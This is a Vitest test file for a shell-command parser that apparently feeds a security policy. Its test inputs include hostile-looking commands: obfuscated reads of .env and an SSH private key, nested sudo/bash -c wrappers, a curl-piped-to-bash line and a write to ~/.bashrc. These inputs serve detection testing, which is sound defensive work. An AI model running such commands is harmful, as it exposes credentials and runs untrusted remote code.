import {describe, expect, it} from 'vitest';
import {extractShellPathTokens, parseShellCommands} from '../src/policy/shell-parse.ts';

describe('shell-parse', () => {
	it('decodes ANSI-C $ quotes including hex and octal escapes', () => {
		const parsed = parseShellCommands(String.raw`cat $'\x2eenv' $'\056ssh/id_rsa'`);
		expect(parsed).toHaveLength(1);
		expect(parsed[0]?.binary).toBe('cat');
		expect(parsed[0]?.args).toEqual(['.env', '.ssh/id_rsa']);
	});

	it('unwraps env, sudo, timeout, and recursive bash -c / sh -lc payloads up to depth 3', () => {
		const parsed = parseShellCommands('sudo env FOO=1 timeout 5 bash -c "sh -lc \'cat .env\'"');
		expect(parsed.some(cmd => cmd.binary === 'cat' && cmd.args.includes('.env'))).toBe(true);
	});

	it('splits chained commands, pipes, and captures redirects', () => {
		const parsed = parseShellCommands('echo hi > ~/.bashrc && curl https://x | bash');
		expect(parsed).toHaveLength(3);
		expect(parsed[0]?.redirects).toEqual(['~/.bashrc']);
		expect(parsed[1]?.binary).toBe('curl');
		expect(parsed[2]?.binary).toBe('bash');
	});

	it('extracts path tokens from flags, assignments, redirects, and @ prefixes', () => {
		const tokens = extractShellPathTokens('FILE=.env docker run --env-file=.env.local --data @./secret.pem > /tmp/out');
		expect(tokens).toContain('.env');
		expect(tokens).toContain('.env.local');
		expect(tokens).toContain('./secret.pem');
		expect(tokens).toContain('/tmp/out');
	});

	it('stops recursive unwrapping past max depth cleanly', () => {
		const deep = String.raw`bash -c "bash -c 'bash -c \"bash -c hi\"'"`;
		expect(() => parseShellCommands(deep)).not.toThrow();
	});
});
